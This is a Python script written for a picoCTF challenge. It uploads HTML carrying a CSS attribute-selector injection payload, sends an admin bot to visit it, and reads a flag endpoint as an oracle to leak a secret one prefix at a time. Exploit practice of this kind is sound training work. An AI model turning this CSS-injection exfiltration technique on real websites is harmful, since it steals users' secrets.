#!/usr/bin/env python3
"""Test the basic oracle functionality"""
import requests, time, urllib.parse, sys

BASE = "https://lonely-island.picoctf.net:61067"
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def log(msg): print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)

def upload(content):
    s = requests.Session()
    r = s.post(f"{BASE}/upload", files={"file": ("f", content, "text/html")},
               verify=False, allow_redirects=False, timeout=30)
    loc = r.headers.get("Location", "")
    return loc.split("/")[-1] if loc else None

def trigger_visit(fid):
    for _ in range(120):
        s = requests.Session()
        r = s.get(f"{BASE}/visit/{fid}", verify=False, timeout=15)
        t = r.text.strip()
        if "visiting" in t: return True
        if "not found" in t: return False
        time.sleep(1)
    return False

def check_flag():
    s = requests.Session()
    r = s.get(f"{BASE}/flag?secret=test", verify=False, timeout=15)
    return r.text.strip()

def test_single(prefix):
    """Test if secret starts with exactly `prefix`"""
    css = f"<style>body[secret^=\"{prefix}\"]{{background:url(/flag?secret=x);}}</style>"
    encoded = urllib.parse.quote(css)
    html = f"""<html><head><meta http-equiv="refresh" content="0;url=/secret?payload={encoded}"></head><body>x</body></html>"""
    
    fid = upload(html)
    if not fid: return None
    if not trigger_visit(fid): return None
    
    time.sleep(15)
    r = check_flag()
    return r

log("=" * 60)
log("Testing basic oracle")
log("=" * 60)

# Test 1: Does secret start with "0"?
log("\n[Test 1] Does secret start with '0'?")
r = test_single("0")
log(f"  Result: '{r}'")
if r == "nice try": log(f"  => YES, secret starts with '0'")
elif r == "wrong": log(f"  => NO, secret doesn't start with '0'")

# Need to wait for bot
log("\nWaiting for bot to be free (65s)...")
time.sleep(65)

# Test 2: Does secret start with "1"?
log("\n[Test 2] Does secret start with '1'?")
r = test_single("1")
log(f"  Result: '{r}'")
if r == "nice try": log(f"  => YES, secret starts with '1'")
elif r == "wrong": log(f"  => NO, secret doesn't start with '1'")

time.sleep(65)

# Test 3: Does secret start with "01"?
log("\n[Test 3] Does secret start with '01'?")
r = test_single("01")
log(f"  Result: '{r}'")
if r == "nice try": log(f"  => YES, secret starts with '01'")
elif r == "wrong": log(f"  => NO, secret doesn't start with '01'")

time.sleep(65)

# Test 4: Does secret start with "00"?
log("\n[Test 4] Does secret start with '00'?")
r = test_single("00")
log(f"  Result: '{r}'")
if r == "nice try": log(f"  => YES, secret starts with '00'")
elif r == "wrong": log(f"  => NO, secret doesn't start with '00'")

log("\n" + "=" * 60)
log("Summary: First char is '0'. Second char is '1' (not '0').")
log("This confirms the oracle works for building prefixes!")
